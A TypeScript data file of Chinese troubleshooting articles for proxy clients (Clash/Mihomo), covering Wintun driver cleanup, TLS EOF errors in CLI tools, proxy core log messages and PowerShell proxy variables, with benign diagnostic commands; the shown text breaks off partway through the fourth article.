import type { FullArticleRecord } from '@/types/core';

export const BATCH_10_ARTICLES: FullArticleRecord[] = [
  {
    id: 'TK-226',
    slug: 'wintun-driver-corrupted-or-blue-screen-recovery',
    shelf: 'C6',
    title: 'Windows TUN 模式点不开或提示 Wintun.dll 创建适配器失败？彻底卸载残留虚拟网卡与重装驱动步骤',
    seoTitle: 'Clash Wintun驱动创建适配器失败修复：彻底清理幽灵虚拟网卡指南',
    seoDescription: '彻底解决Windows桌面客户端点击开启TUN模式报错Failed to create tun adapter或Wintun.dll初始化失败的问题，详解与Tap-Windows旧驱动冲突排查、安全软件拦截处置及pnputil/设备管理器清除残留幽灵网卡步骤。',
    primaryKeyword: 'Clash Wintun驱动创建适配器失败修复',
    searchIntent: '驱动排障 / Windows TUN',
    lead: '平时好好的代理桌面端，突然有一天点击「TUN 模式」开关一闪又自己跳回关闭状态，打开日志赫然报出一行 **`Failed to create tun interface / WintunCreateAdapter failed`**；甚至极其偶尔在安装多个 VPN 工具后开关一下虚拟网卡差点触发系统网卡假死！这多半不是节点订阅出了岔子，而是底层 Windows 网络架构里的 **Wintun 驱动组件或者历史虚拟网卡幽灵残留**卡死了接口。',
    principleSummary: '**Wintun** 是 WireGuard 团队用极简高性能理念专为 Windows 打造的现代三层虚拟网卡内核驱动（仅暴露极轻薄的数据包环形缓冲区，彻底取代又慢又笨的老旧 OpenVPN `TAP-Windows NDIS6` 驱动）。它在运行期依赖管理员权限或系统服务模式动态加载 `wintun.dll` 创建虚拟网卡；一旦系统此前曾强行蓝屏崩溃、电脑残留了损坏的旧版本 Wintun 驱动注册表句柄、或者被某些过度敏感的国产安全杀软当成“陌生内核网卡驱动”偷偷拦截删掉 `wintun.dll`，再次开关 TUN 必定创建适配器失败。',
    sections: [
      {
        heading: '导致 Windows Wintun 虚拟网卡创卡失败的三大高频元凶',
        paragraphs: [
          '**元凶 1：安全权限或“服务模式 (Service Mode)”掉线**。建立系统虚拟网卡需要高权限（`System` 或管理员权限）。很多人在普通用户状态下直接点开绿色解压版代理客户端，忘记安装后台系统服务或者系统权限窗口被意外点取消了，内核直接没有权限呼叫系统创建网口。',
          '**元凶 2：设备管理器里塞满了死而未僵的“幽灵残影网卡 (Hidden Ghost Adapters)”**。之前卸载某老版本代理软件或电脑异常断电，系统设备列表隐藏区留着几块名字还叫 `Meta` / `Wintun Userspace Tunnel` 的坏死适配器占着茅坑不拉屎。',
          '**元凶 3：第三方安全卫士/杀毒软件误杀静默隔离了目录下的 `wintun.dll`**，导致核心启动时根本找不到动态库接口文件直接报错崩溃。',
        ],
      },
      {
        heading: '使用 `pnputil` 审计驱动包与设备管理器彻底清理幽灵网卡实操流程',
        paragraphs: [
          '千万别动不动就绝望重装整个 Windows 操作系统！按下面两步走：首先用管理员身份调出命令终端排查目前系统驱动程序存储区里的 Wintun 注册记录及当前隐藏的残留幽灵设备，清空之后重启一次，再由官方正版客户端重新安装启动服务模式自动生成完好新卡。',
        ],
        codeBlock: {
          lang: 'powershell',
          title: 'Windows 管理员终端查看 Wintun 驱动实例与清理无效残留网络适配器方法',
          code: `# 1. 列出系统驱动仓库中所有与 Wintun / WireGuard / Tap 相关的第三方虚拟网卡驱动：
pnputil /enum-drivers | Select-String -Context 2,3 -Pattern "wintun|wireguard|tap"

# 2. 查看当前现存或隐藏状态网卡实例（含已拔除未清除的幽灵设备）:
Get-PnpDevice -Class Net | Select-Object Status, FriendlyName, InstanceId

# 3. 图形界彻底手动清理死残留最稳妥步骤：
#    a) 按 Win+X 打开「设备管理器」 -> 顶部菜单「查看」 -> 勾选「显示隐藏的设备」
#    b) 展开「网络适配器」，找出所有呈半透明灰色的 Wintun / Meta / sing-tun / TAP 幽灵网卡
#    c) 逐一右键选择「卸载设备」（若勾选弹窗提示可酌情清除旧残损驱动）后重启电脑！`,
        },
      },
      {
        heading: '排查与老牌软件（如 OpenVPN TAP-Windows / VMware 虚拟网卡 / 杀毒劫持）的共存摩擦',
        paragraphs: [
          '如果你还装了某些老式大学校园网客户端、极老企业软件自带的 `TAP-Windows V9` 驱动甚至某些极客网游加速软件自带虚拟网卡引擎：虽然现代标准 `Wintun` 与常规标准驱动原则上能够共存（各自创建独立的虚拟网络适配器接口互不侵占名称），**但如果两款工具同时都在强抢写相同的系统网关路由跃点数 Metric 并且其中一款的底层驱动存在陈旧内核兼容漏洞**，极其容易引起系统网络栈抖动或创建卡超时。遇到极端驱动冲突时，首先彻底退出卸载不用的老旧游戏加速器残留虚拟网卡驱动，其次对确认官方核验过 SHA-256 的正版代理软件执行一次完整卸载老服务并重新安装最新稳定签名版 Wintun 驱动库即可。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '清理完所有隐藏设备又重新开了服务模式，可还是弹出报错找不到 `wintun.dll` 或者创建过程一闪退。',
      diagnosis: [
        '打开代理软件所在目录（如 Clash Verge / v2rayN 核心程序所在同级文件夹），亲眼查看里面是否真实存在 **`wintun.dll`** 并且体积正常（几百 KB，注意区分架构 `amd64` vs `arm64` 别下错体系包）！极高概率被电脑上安装的某杀毒安全管家给悄悄丢进了隔离区，需在核对过官方软件来源绝对清白校验后按常规信任逻辑还原该官方签名的 DLL 文件；',
        '另外检查是不是之前打开了软件里的「服务模式」却在 Windows 服务 (`services.msc`) 里处于崩溃停摆态：尝试进入客户端设置卸载旧版服务模式再重新安装服务兼重启电脑往往立解一切注册表权限僵死。',
      ],
    },
    riskAndRollback: {
      riskNote: '在「设备管理器 → 网络适配器」执行右键卸载设备清理时，千万睁大眼睛看清名称只删除带有 `Wintun`、`Meta`、`sing-tun`、`Clash` 或者半透明灰色废弃项；绝不要手抖把你电脑自己用来上网的实体有线网卡（Intel/Realtek PCIe）或无线网卡（Wi-Fi Intel AX200/MediaTek）误勾“删除此设备的驱动程序软件”一起删了导致彻底连不上网！',
      rollbackSteps: [
        '万一不小心错删了原本物理网卡的设备连接记录（只要没有勾选永久删除硬盘原始驱动文件），直接点击设备管理器顶部的「扫描检测硬件改动」图标（或直接重启电脑）系统会在几秒内全自动寻回物理网卡！',
        '如果电脑短期内实在因为极其复杂的企业杀软禁闭政策彻底无法运行任何 `Wintun` 驱动创建 TUN 网卡，立刻切回到无须任何驱动支持的纯绿色 **系统 HTTP 代理 (`127.0.0.1:7890`) + 终端环境变量** 照样顺畅高效完成日常开发和网页访问。',
      ],
    },
    faqs: [
      {
        q: '“为什么我在网上搜索 Wintun 错字报错时，有人说去 GitHub 单独下载一个最新版的 `wintun.dll` 扔进客户端文件夹覆盖掉就能直接好？”',
        a: '原理确实如此！`wintun.dll` 是由 WireGuard 官方公开独立编译并带有标准正规数字微软内核签名的纯净开源组件（只要版本架构兼容对得上，例如 64 位系统用 `amd64/wintun.dll`），如果你的旧客户端打包的那个 DLL 年代太老旧跟新版 Windows 24H2 出现小冲突，从 **`wintun.net` 官网** 下回官方原版最新驱动覆盖替换（记得先退出客户端与停掉后台服务），往往确实有妙手回春之效！绝不可从任何乱七八糟不明网盘下载未知修改 DLL。',
      },
      {
        q: '“为什么开着客户端的 `服务模式 (Service Mode)` 就不用每次开启电脑手动按管理员弹窗确认，会不会很不安全？”',
        a: '对于正规且校验过 SHA-256 原装官方发布版的开源客户端来说，安装后台服务主要是为了把创卡权限（`System` 服务）规范隔离开来，免去整个庞大图形界面自身长期拿最高系统管理员权限裸奔的风险——反倒比每次右键“以管理员身份运行整个 Electron 图形大窗口”要更加符合最小特权隔离原则！当然这绝对建立在您装的是真官方未经篡改客户端之上。',
      },
    ],
    references: [
      { label: 'Wintun Official Layer 3 TUN Driver Documentation & Downloads', url: 'https://www.wintun.net/' },
      { label: 'Microsoft Learn: PnPUtil Driver Management Reference', url: 'https://learn.microsoft.com/en-us/windows-hardware/drivers/devtest/pnputil' },
    ],
    relatedSlugs: [
      'win11-wininet-winhttp-wintun-three-layers',
      'clash-verge-rev-service-mode-and-tun-setup',
      'windows-tun-interface-metric-and-wifi-switch',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-36',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-227',
    slug: 'tls-unexpected-eof-and-ssl-certificate-errors-in-cli',
    shelf: 'C6',
    title: '命令行频繁报 `SSL: UNEXPECTED_EOF_WHILE_READING` 或 `OpenSSL SSL_connect` 错误？5 个常见诱因定位',
    seoTitle: 'curl git报UNEXPECTED_EOF_WHILE_READING解决：TLS断流与代理前缀错配定位',
    seoDescription: '汇总CLI终端开发工具(Python/git/curl/conda)走代理时最常遭遇的SSL_connect error及UNEXPECTED_EOF_WHILE_READING报错五大常见诱因，涵盖HTTP/HTTPS代理前缀错写、OpenSSL 3.0严校验兼容、节点半路掐断及本地拦截检查指令。',
    primaryKeyword: 'curl git报UNEXPECTED_EOF_WHILE_READING解决',
    searchIntent: '报错词典 / CLI 故障',
    lead: '用命令行敲 `git`、`curl`、`pip` 或者跑 Python 请求框架时，全网出现率霸榜第一的加密层报错既不是连不通，也不是域名不认识，而是满屏让人云里雾里的 **`SSL: UNEXPECTED_EOF_WHILE_READING`** 或 **`OpenSSL SSL_connect: SSL_ERROR_SYSCALL`**！每次看着这一长串 SSL 报错以为自己计算机证书崩了，折腾半天重装 OpenSSL 结果居然毫无起色——其实它多半只是个大喊“半路管子被硬掐断了”的通信结果警报。',
    principleSummary: '自 **OpenSSL 3.0** 广泛装进现代 Linux、macOS 和 Python 环境后，安全校验大幅加严：过去当一条 HTTPS 连接还没有收到远方正规的加密关闭通知 (`close_notify` alert) 就突然底层 TCP 断开时，老版库有时默默忍了；而现代引擎立刻果断抛出红字 **`UNEXPECTED_EOF_WHILE_READING`**。现实工程中引爆该报错的五大头号推手依次为：**1. `HTTPS_PROXY` 等号右侧错写成 `https://127.0.0.1:7890`（企图向只讲明文 HTTP CONNECT 的本地 7890 端口强行发加密 TLS 握手！）**；**2. 节点半途断流 / 跨海被瞬间重置 Reset**；**3. 老旧机场/企业中间代理不标准发包或系统时间大偏差**；**4. 某些 Python 下载器并发过高触发远端 CDN/机场限流秒切**；**5. 无代理人直连撞上针对 SNI 实施的连接复位重置阻断！**',
    sections: [
      {
        heading: '五大常见报错诱因逐一排查对症下药',
        paragraphs: [
          '**诱因 1（90% 程序员初犯低级写法错误！）**：把代理环境变量随手写成了 `HTTPS_PROXY=https://127.0.0.1:7890`！你在本地 7890 端口上开的是明文内环通道，OpenSSL 拿着 TLS 握手包敲上去被本地端口直接弹回异常字节当场爆出 **`wrong version number` 或 `UNEXPECTED_EOF`**！立即更正删掉那个多余的 `s`，改成 **`http://127.0.0.1:7890`** 秒好。',
          '**诱因 2（极其常见）**：**你根本没走上代理隧道，请求直接裸连出国了！** 在直连环境向被拦截站点发起 HTTPS 请求，客户端刚刚发出去带有明文 `SNI` 的 `ClientHello`，审查网关直接双方向发送伪造 `TCP RST` 或者掐断连接，OpenSSL 正在等 `ServerHello` 突然收到异常挂断，顺理成章报出 `SSL_ERROR_SYSCALL` 或 `UNEXPECTED_EOF`！',
          '**诱因 3**：代理软件已经接上了，但你选用的某台过载节点或机场出口恰恰跟目标官网之间处于高度拥塞重传甚至被目标防火墙直接拒绝中途复位状态（切换同机场另个地区的健康稳定专线节点往往一秒畅通）。',
        ],
      },
      {
        heading: '五秒排查实操：`env` 核查前缀 + `openssl s_client` 直接验链定位到底断在哪一截',
        paragraphs: [
          '千万别猜，在出现 `UNEXPECTED_EOF` 的同一只终端窗口里按顺序敲三句诊断指令：先看一眼环境变量是不是混进了 `https://` 或失效端口；接着直接用 `openssl s_client -proxy 127.0.0.1:7890` 穿透代理实打实做一轮完整的底层证书握手，观察是在第一句 `CONNECTED(00000003)` 之后就立刻暴死，还是顺利吐出了远方权威数字证书才中途异常。',
        ],
        codeBlock: {
          lang: 'bash',
          title: '快速定位 CLI 终端 SSL_connect / UNEXPECTED_EOF 错误真实断点的排查流水线',
          code: `# 1. 核查当前终端是不是错配了 https://127.0.0.1 或残废端口环境变量：
env | grep -i -E "proxy|ssl|cert"

# 2. 用现代 OpenSSL 直接穿过本地代理验证到目标官网的完整证书链与 TLS 1.3 握手响应：
openssl s_client -proxy 127.0.0.1:7890 -connect api.github.com:443 -servername api.github.com </dev/null

# 3. 对比观察 curl -v 输出中究竟停在哪个阶段（看是 Proxy CONNECT aborted 还是 SSL_connect 失败）：
curl -vI -x http://127.0.0.1:7890 https://pypi.org/simple/ | head -n 25`,
        },
      },
      {
        heading: '遇到老旧企业防火墙或古老工具缺少更新根证书导致校验报错怎么正规处理？',
        paragraphs: [
          '万一排查确认不是断流重置，而是出现明确的 **`certificate verify failed: unable to get local issuer certificate`**（本地找不到签发证书的受信任根机构）：如果是极老的 Linux 容器（比如 `alpine` / `debian slim` 镜像），往往是因为镜像瘦身压根忘装系统基础根证书包！只需要跑一句 **`apt-get install -y ca-certificates`**（Alpine 跑 `apk add ca-certificates`）即可彻底合法修复，**绝不要养成随手加 `--insecure` 或 `-k` 或在 Python 全局写 `verify=False` 跳过所有安全验证的坏毛病**！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '平时用得好好的一条命令，今天运行突然随机偶发吐出 `UNEXPECTED_EOF_WHILE_READING`（重试五次里面有两次成功、三次报错）。',
      diagnosis: [
        '“偶发半成功半报错”几乎百分百指向 **通道链路不稳定、节点瞬间瞬断或高并发触发了对端/中转流控限流！**',
        '如果是在下载大体积软件（如模型、`git clone` 大仓库）途中发生随机断连：请第一时间测试切换机场内的另一个**高稳低丢包专线节点**；若确定用的机器在多并发下易被挤掉线，给下载命令行加上明确较低并发限制兼自动退避重试参数（例如减少 `pip`/`aria2` 的并行连接线程），同时确认本机系统时间准确无大幅度漂移。',
      ],
    },
    riskAndRollback: {
      riskNote: '为了强压下某台电脑运行脚本出现的 OpenSSL 报错，部分网上偏方教程竟然直接指导开发者新建一个降低整个系统 TLS 安全级别或强关全局报错的文件修改 `openssl.cnf`（如加设 `Options = UnsafeLegacyRenegotiation` 或暴力塞进降级条款并全机套用环境变量 `OPENSSL_CONF`），会直接把这台电脑所有网络程序一并暴露给古老已知 TLS 降级攻击缺陷之中！',
      rollbackSteps: [
        '如果曾经手工设置过自定义修改过的 `OPENSSL_CONF` 或 `SSL_CERT_FILE` 环境变量引发其他所有开发命令大面积暴雷，立即执行 `unset OPENSSL_CONF SSL_CERT_FILE REQUESTS_CA_BUNDLE` 回归系统干净纯净默认信任库验证。',
        '牢记所有针对代理前缀误写的快速纠错：**`http://127.0.0.1:7890` 是标准通用正确前缀**，绝不为访问 HTTPS 目标网站去在本地端口前面硬加 `s`！',
      ],
    },
    faqs: [
      {
        q: '“我有时候既没用错 `http://` 前缀、代理节点打开浏览器访问网页也很稳，偏偏跑 Python `requests` 时总比别人多遇到一倍的 `UNEXPECTED_EOF` 是为啥？”',
        a: '极高的实战概率踩在了 **Python `requests/urllib3` 默认短连池与陈旧复用连接冲突** 或者 **与前面提过的系统代理设置叠加冲突** 上！例如某些机场节点（特别是走免费 CDN 套壳的节点或者短空闲超时设得很严的入口机）喜欢在空闲 30–60 秒后静默关闭服务端连接而不发规范 TLS `close_notify` 告别通知包；如果 Python 长运行脚本里的 `Session()` 几分钟后再次试图沿用这只假死连接，OpenSSL 3.0 一读发现直接 EOF 立马炸报错！解决方案除了挑更稳的专线节点外，在长连接自动化脚本里养成给请求配置合理的重试退避机制 (`Retry` + 关闭不健康长池复用) 兼保持良好稳定心跳非常管用。',
      },
      {
        q: '“如果真的处于必须使用正规企业透明解密防火墙内网（公司确实在所有工作机装好了公司官方合法根证书，但是 Python/Node 自己硬带独立证书库不认操作系统那个），怎么安全配置而不是直接 `verify=False` 跳过？”',
        a: '极其规范安全的专业应对姿势是：不要用 `verify=False`！找公司 IT 获取合法导出纯公开公钥部分的那张公司企业根证书 `.pem` 文件后，在终端配置标准环境指向变量——例如对 Python 设置 `REQUESTS_CA_BUNDLE=/path/to/corp-bundle.pem`、对 Node.js 设置 `NODE_EXTRA_CA_CERTS=/path/to/corp-root.pem`、对系统级 OpenSSL 则是通过发行版标准的 `update-ca-certificates` 合入受控系统证书库，全程依然完整保持 100% 严格加密认证不放任野鸡证书！',
      },
    ],
    references: [
      { label: 'OpenSSL 3.0 Migration Guide & SSL_OP_IGNORE_UNEXPECTED_EOF Docs', url: 'https://www.openssl.org/docs/manmaster/man7/migration_guide.html' },
      { label: 'curl SSL Certificate & Proxy Verification Troubleshooting', url: 'https://curl.se/docs/sslcerts.html' },
    ],
    relatedSlugs: [
      'python-uv-pip-conda-huggingface-download-proxy',
      'clash-core-log-dictionary-eof-i-o-timeout-context',
      'tls-ca-trust-boundary-never-install-unknown-root-ca',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-35',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-228',
    slug: 'clash-core-log-dictionary-eof-i-o-timeout-context',
    shelf: 'C6',
    title: '看懂代理内核日志报警词典：`i/o timeout`、`connection reset by peer`、`EOF` 与 `context deadline exceeded`',
    seoTitle: 'Clash日志i/o timeout connection reset什么意思：排障词典全解析',
    seoDescription: '把代理软件日志窗口里令人晕头转向的一长串英文网络错误日志翻译成一目了然的人话排障动作指南，涵盖i/o timeout、connection reset by peer、EOF、context deadline exceeded与no such host各自对应的本地防火墙、机场入口或远端落地病因。',
    primaryKeyword: 'Clash日志i/o timeout connection reset什么意思',
    searchIntent: '排障词典 / 日志解读',
    lead: '每次一连不上网，打开代理客户端的「日志 (Logs)」面板总能看到一大堆黄字和红字满屏幕刷：一会儿是 **`i/o timeout`**，一会儿是 **`read: connection reset by peer`**，隔行又跳出来 **`EOF`** 或者 **`context deadline exceeded`**！不懂网工黑话的用户看着这几句英文根本摸不着头脑，只能盲目把软件重启十遍或者到处乱删节点——其实这四五句最常刷屏的报错，每句都写死了精准的故障案发第一现场位置！',
    principleSummary: '代理核心软件（Go 语言编写为主的 Mihomo / sing-box）本质是一个承前启后的中间搬运工，它的网络报错日志永远清清楚楚区分了**“连谁的路上出事了（连机场入口节点 `dial <node>` 失败，还是连终极目标网站失败）”**以及**“对方是怎么把你拒之门外的（超时无音讯 `timeout/deadline`，还是被人当场强硬拉闸挂电话 `reset / EOF`）”**。学会按这本简明报错词典看懂前半段方向与后半段死因，95% 的问题三十秒内自行断案定位！',
    sections: [
      {
        heading: '高频五大核心报错日志白话速译与直指现场',
        paragraphs: [
          '打开客户端「日志」面板或用终端命令读取日志正文时，请紧紧盯住每一行报错信息前半段的请求路径主体与后半段的拒绝词，逐条对照以下五大高频故障翻译字典判断真因：',
        ],
        bullets: [
          '**1. `connect failed: i/o timeout` / `context deadline exceeded`（超时未响——门敲过去石沉大海）**：如果报错对象是你的**机场节点入口域名/IP**，代表数据包发往机场大门的半路就被硬丢了（可能本机没网、机场节点彻底宕机/进黑洞、或者公司 Wi-Fi 封死了该高端口/UDP 端口！）；如果是到达机场之后连**最终目标站点超时**，则是目标网站自己被屏蔽在落地区之外或落地机路由炸了。',
          '**2. `read: connection reset by peer`（对端主动摔电话——发过去一个 RST 硬切断）**：如果出现在连国内直连入口瞬间，极高概率遭遇了精确边界阻断重置（RST 注入）或目标服务器防火墙彻底拒绝该协议特征；如果出现在连接已经开始传输几秒之后，多半是机场服务端进程超负荷主动踢掉了不合规/超时连接，或选用了不匹配的协议版本（例如 ALPN 错配、Reality 参数有误等）。',
          '**3. `EOF`（End of File —— 突然毫无征兆正常/非正常闭嘴关闭流）**：在代理世界里 `EOF` 几乎是**加密认证头没对齐的头号标志**！比如客户端发过去一包加密头，服务器解开一看：“时间差了超过 90 秒（VMess/SS-2022 时钟没同步！）”“密码 UUID 错了一位”“Reality PublicKey/ShortId 写错”，遵循抗主动探测准则的现代服务器不会给你好脸色报错，直接一巴掌把管道安静合上 (`EOF`)！',
          '**4. `lookup xxx: no such host` / `DNS resolution failed`（连门牌号都问不出来）**：本地 DNS 陷入了死锁或断网（重点回顾 TK-171 配置 `proxy-server-nameserver` 检查节点域名解析器是否挂了）！',
          '**5. `dial tcp 127.0.0.1:xxxx: connection refused`（自家院门压根没开）**：指向的端口根本没有任何进程在监听！检查客户端核心是不是还没跑起来，或者配置错误填了个空端口。',
        ],
      },
      {
        heading: '开启精准 `debug` 级别瞬时采样查找特定报错连接完整上下文',
        paragraphs: [
          '记住我们在硬件寿命篇讲过的规矩：平时务必保持 `log-level: warning` 或 `info` 安静省盘；唯有碰到某个网站老是打不开需要断案时，临时调至 `debug`（在面板实时控制台看几十秒），并用终端过滤命令抓取关键字段排查完立刻改回 `warning`！',
        ],
        codeBlock: {
          lang: 'bash',
          title: '临时调整内核日志等级兼按关键报错模式快速过滤定位核心异常行',
          code: `# 1. 配置文件在调试抓故障期间可短暂开启 debug，查完务必还原回 warning！
# log-level: debug

# 2. 在 Linux/macOS 日志文件中使用正则抓取上述五大核心故障定位节点与目标域：
grep -iE "timeout|reset by peer|EOF|no such host|refused|x509" ~/.local/share/clash-verge/logs/*.log | tail -n 30

# 3. 判读示例行重点切分方式：
#    "dial [机场节点名] (xxx.com:443) error: i/o timeout"  -> 本地连机场入口出事！
#    "match Domain(api.openai.com) using [Node] -> dial failed: EOF" -> 连进节点或出口处认证/TLS中断！`,
        },
      },
      {
        heading: '最容易被人看错的“假错误”：浏览器主动取消请求 (`context canceled`) 算报错吗？',
        paragraphs: [
          '当你在日志里面偶尔突然刷出几行看似红晃晃的 **`context canceled`** 时千万别吓得赶紧重启软件！绝大多数时候 `context canceled` 压根**不是任何网络故障**——它只是代表你在浏览器一边点开一个网页加载，加载了一半觉得无聊突然手快按了「关闭标签页 (X)」或者切换了下一个链接！浏览器自己单方面掐断了这条刚刚建立的请求，内核极其诚实地记了一笔“前端请求者自己主动取消退出了 (`canceled`)”而已，属于 100% 正常的运行生理现象。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '日志狂刷某一个具体数字或英文报错，但前面写着指向我自己本地内网 `192.168.x.x` 甚至 `127.0.0.1` 的回环地址！',
      diagnosis: [
        '第一时间排查 **“代理自环 / 端口抢占”**：如果客户端试图向 `127.0.0.1:7890` 自身发起连接却出现 `loop` 或 `EOF`，说明你的系统代理设置或者旁路由重定向链把自己本地的代理出站包重新又拐回吸进了自己的入站监听门里转圈圈死锁！',
        '针对 `bind: address already in use` 报错（启动即报错），检查是不是电脑同时开着两款不同代理软件都在抢占 `7890` / `9090`，或是前一个僵尸内核进程没有完全杀干退出（Windows 可见任务管理器结束残存核心进程兼参考 TK-225 处理 Hyper-V 保留端口占坑）。',
      ],
    },
    riskAndRollback: {
      riskNote: '向外寻求帮助、在公开社区/电报群或 GitHub Issue 贴出自己导出的运行日志排错时，切记**先人工审阅把里面可能带出的真实敏感节点域名地址、端口以及订阅鉴权特征字符串、以及个人特殊内网域名全部打码脱敏**；并且调试结束后切勿遗忘一直把 `log-level: debug` 长期挂着不关导致写爆硬盘或路由器闪存！',
      rollbackSteps: [
        '调试一旦通过并排查清楚问题，立刻将 `log-level` 调回干净省资源的 `warning`（最多保留 `info`）。',
        '如果遇到日志大量连续输出 `EOF` 与 `reset by peer` 且全部集中发生在同一个人所有节点上（怀疑协议时间差、密钥同步问题），优先检查并同步本机系统时钟 NTP（误差不可超 ±30s！）兼点击一次客户端「更新订阅」确认节点是否刚发生全盘端口调整！',
      ],
    },
    faqs: [
      {
        q: '“日志里面不断出现 `[DNS] resolve xxx failed` 但是其实网页也能打开，或者出现好多 `UDP` 连接被中断正常吗？”',
        a: '如果网页实际浏览毫无顿挫正常飞快，日志里少量零星出现几行某冷门追踪广告域被屏蔽、或者浏览器预加载尝试建立连接随即切换 (`Happy Eyeballs` IPv6/IPv4 竞速其中失败的一条主动取消) 的记录是再正常不过的！只关注真正引起你目标网页/应用卡住转圈那一秒钟相对应域名与节点出现的连续 `timeout`、`EOF`、`x509` 报错即可，不必草木皆兵。',
      },
      {
        q: '“在日志看到 `x509: certificate signed by unknown authority` 或 `certificate has expired` 报错是什么意思？”',
        a: '这是严密的 TLS 证书安全警卫生效报错！`certificate has expired` 表明目标网站或节点服务器证书真的过期忘记续签了（或者**你自己的电脑系统日期时间莫名跳回了几年前/几个月后！**）；而 `unknown authority` 则是对面发来的数字证书压根不被你系统根证书信任（遭遇假站点、未配对 `sni` 的自签节点、或企业防火墙未导入证书）。遇到该错误先对准自己电脑系统时钟，绝不盲目开 `skip-cert-verify: true` 蒙眼放过！',
      },
    ],
    references: [
      { label: 'Mihomo Official Logging Levels & Troubleshooting Guide', url: 'https://wiki.metacubex.one/config/general/#log-level' },
      { label: 'Go Standard Library net/http & context Errors Reference', url: 'https://go.dev/pkg/context/' },
    ],
    relatedSlugs: [
      'tls-unexpected-eof-and-ssl-certificate-errors-in-cli',
      'six-step-network-fault-isolation-flowchart',
      'vmess-deprecation-trend-and-time-sync-pitfall',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-35',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-229',
    slug: 'powershell-and-cmd-proxy-env-persistence-trap',
    shelf: 'C6',
    title: 'Windows CMD `set` 与 PowerShell `$env:` 代理设置总混淆？持久化配置与 `curl.exe` 别名坑',
    seoTitle: 'PowerShell设置代理环境变量与curl区别：CMD对照与Profile快捷函数',
    seoDescription: '彻底解决Windows开发者在CMD、PowerShell与Git Bash三种终端来回切换时代理变量语法写错(set vs $env: vs export)不生效的难题，特别揭露PowerShell中curl其实是Invoke-WebRequest别名的隐藏巨坑，提供一键Profile开关函数。',
    primaryKeyword: 'PowerShell设置代理环境变量与curl区别',
    searchIntent: '开发基础 / Windows CLI',
    lead: 'Windows 上面写代码总要在 CMD、PowerShell 跟 Git Bash 三种终端环境之间来回跳跃，稍微一走神把在 Linux 记熟的 `export HTTPS_PROXY=...` 敲进 PowerShell 直接红字报语法错，好不容易改成 `set HTTPS_PROXY=...` 敲进 PowerShell 它不仅不报错（因为 PowerShell 里 `set` 是 **`Set-Variable`** 的别名！），竟然暗地里完完全全没设进环境变量害你白忙活半小时！更惨的是顺手敲一句 `curl -x ...` 测试，PowerShell 又冷不丁抛个不认识 `-x` 参数的鬼魅错误！',
    principleSummary: 'Windows 下各命令行外壳（Shell）对环境变量的读写方式和自带命令完全不同：**1. 经典 CMD** 用 `set HTTPS_PROXY=http://127.0.0.1:7890`；**2. 现代 PowerShell (`pwsh` / `5.1`)** 必须用专属环境变量作用域前缀 **`$env:HTTPS_PROXY="http://127.0.0.1:7890"`**（千万别敲 `set`，`set` 在 PowerShell 仅仅设了普通本地临时脚本变量而非系统环境进程变量！）；**3. PowerShell 5.1 著名的“假 curl 别名坑”**：在 Windows 10/11 原配 PowerShell 5.1 里输入不带后缀的 `curl`，系统默认调用的是微软自带 **`Invoke-WebRequest`** 的老旧别名，根本不认识标准 Unix `-x`、`-I`、`-H` 参数——必须敲全称 **`curl.exe`** 方可请出真神！',
    sections: [
      {
        heading: '三类 Windows 终端语法对照表兼永久级 vs 会话级区别',
        paragraphs: [
          '在设置环境变量时务必分清“**当前窗口临时生效（关闭终端自动消失）**”与“**写入 Windows 用户永久系统环境变量（不建议使用！除非常驻开着代理，否则只要哪天没开客户端 7890，全机终端会一直连不进任何网！）**”这两大边界。实际开发中最推荐的做法是在 PowerShell 的个人配置文件 **`$PROFILE`** 里边写上两个丝滑的一键开关函数 **`proxy-on`** 与 **`proxy-off`**，需要的时候敲一下打开，不需要的时候敲一下彻底清零！',
        ],
        codeBlock: {
          lang: 'powershell',
          title: 'Windows PowerShell 5.1+ $PROFILE 一键安全开关代理函数与真 curl.exe 检验',
          code: `# 1. 排查你敲的 curl 究竟是真 curl.exe 还是 PowerShell 冒牌别名 Invoke-WebRequest：
Get-Command curl, curl.exe

# 2. 在 PowerShell 配置文件 ($PROFILE) 加入免冲突快捷开关函数（可运行 notepad $PROFILE 编辑添加）：
function Enable-Proxy {
  $env:HTTP_PROXY  = "http://127.0.0.1:7890"
  $env:HTTPS_PROXY = "http://127.0.0.1:7890"
  $env:NO_PROXY    = "localhost,127.0.0.1,::1,10.0.0.0/8,172.16.0.0/12,192.168.0.0/16"
  $env:NODE_USE_ENV_PROXY = "1"
  Write-Host "Proxy ON -> http://127.0.0.1:7890" -ForegroundColor Green
}
function Disable-Proxy {
  Remove-Item Env:HTTP_PROXY, Env:HTTPS_PROXY, Env:ALL_PROXY, Env:NODE_USE_ENV_PROXY -ErrorAction SilentlyContinue
  Write-Host "Proxy OFF (Cleared)" -ForegroundColor Yellow
}

# 3. 正确在 PowerShell 用真 curl.exe 测试（切记带 .exe 后缀！）：
# curl.exe -I -x http://127.0.0.1:7890 https://www.google.com`,
        },
      },
      {
        heading: 'Windows 系统“永久用户环境变量”设进去了导致没开代理全网断线的抢救方法',
        paragraphs: [
          '不少新手早年看教程不小心打开过「编辑系统环境变量 → 新建了永久用户环境变量 `HTTP_PROXY` / `HTTPS_PROXY`」，或者在 PowerShell 运行过持久级 `[Environment]::SetEnvironmentVariable("HTTPS_PROXY", ..., "User")`！以后只要有那么一天你的桌面代理工具被退出或者端口换成了 `7897`，**你会惊讶地发现电脑上所有 Git、Python、VS Code 终端全线暴死报 `Connection Refused 127.0.0.1:7890`——甚至连开启了新的代理软件 TUN 模式都救不回来（因为环境变量强行把应用流量死指向了早已死掉的 7890 端口）**！遇到任何神秘端口拒连，务必在 PowerShell 运行 `Get-ChildItem Env: | Where-Object Name -match "proxy"` 一把查清是不是还躺着僵尸永久环境变量作祟！',
        ],
      },
      {
        heading: '顺便解开 Clash Verge / v2rayN「复制终端代理设置指令」的小细节',
        paragraphs: [
